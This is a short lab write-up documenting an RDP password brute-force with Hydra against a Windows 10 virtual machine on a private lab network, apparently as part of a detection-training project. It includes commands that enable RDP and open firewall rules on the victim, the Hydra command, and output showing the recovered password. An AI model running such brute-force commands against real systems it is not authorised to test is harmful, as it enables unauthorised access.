# Attack 01 - RDP Brute Force

## MITRE ATT&CK
- **T1110 - Brute Force** (T1110.001 Password Guessing)

## Objective
Simulate an attacker attempting to gain RDP access to the Windows victim using a password list.

## Tools
- Kali Linux, Hydra v9.6

## Target
- Windows 10 victim: `192.168.56.102`, RDP port 3389
- Account: `labuser`

## Victim Setup (before the attack)

RDP is off by default on Windows 10, so the account and access were configured first:

```powershell
net user labuser Passwrd123! /add
netsh advfirewall firewall set rule group="File and Printer Sharing" new enable=Yes
Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -name "fDenyTSConnections" -value 0
Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
net localgroup "Remote Desktop Users" labuser /add
```

![Enable RDP on victim](../screenshots/windows-victim-labuser.png)

## Command

```bash
hydra -l labuser -P /home/mehul/passwords.txt rdp://192.168.56.102
```

## Attack Result

First run failed because RDP was not yet enabled for the account:
```
[ERROR] freerdp: The connection failed to establish.
[3389][rdp] account on 192.168.56.102 might be valid but account not active for remote desktop
```

After enabling Remote Desktop for `labuser` on the victim, a second run succeeded:
```
[3389][rdp] host: 192.168.56.102   login: labuser   password: Passwrd123!
1 of 1 target successfully completed, 1 valid password found
```

![Hydra RDP brute force](../screenshots/hydra-rdp-bruteforce.png)

## Notes
- Password list used a small custom wordlist including the real password, for a predictable lab result.
- Real-world brute forcing would use far larger wordlists and would be rate-limited by lockout policies; this lab has no account lockout configured.

## Next
Detection: [detections/01-rdp-bruteforce.spl.md](../detections/01-rdp-bruteforce.spl.md)